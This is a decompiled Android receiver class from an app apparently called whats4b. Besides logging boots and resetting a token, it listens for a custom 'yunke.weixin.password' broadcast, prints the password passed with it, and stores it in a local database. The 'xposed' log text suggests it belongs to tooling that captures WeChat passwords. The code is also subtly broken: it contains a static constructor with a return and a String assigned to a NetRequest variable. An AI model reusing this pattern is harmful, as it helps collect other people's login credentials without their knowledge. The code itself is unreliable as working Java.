package com.yunke.whats4b;
public class BootReceiver extends android.content.BroadcastReceiver {
    private static String TAG = "BootReceiver";

    static BootReceiver()
    {
        return;
    }

    public BootReceiver()
    {
        return;
    }

    public void onReceive(android.content.Context p4, android.content.Intent p5)
    {
        if (!p5.getAction().equals("android.intent.action.BOOT_COMPLETED")) {
            if (!p5.getAction().equals("yunke.weixin.password")) {
                if (p5.getAction().equals("com.yunke.tokenreset")) {
                    com.yunke.whats4b.NetRequest.getNetRequest(0).resetToken(p4);
                }
            } else {
                com.yunke.whats4b.database.DBManager v4_1 = com.yunke.whats4b.database.DBManager.getInstance(p4);
                com.yunke.whats4b.NetRequest v5_5 = p5.getStringExtra("pwd");
                System.out.println(new StringBuilder().append("Launch xposed app111:").append(v5_5).toString());
                v4_1.addPassword(v5_5);
            }
        } else {
            com.yunke.util.YunkeLog.v(com.yunke.whats4b.BootReceiver.TAG, "boot start");
        }
        return;
    }
}
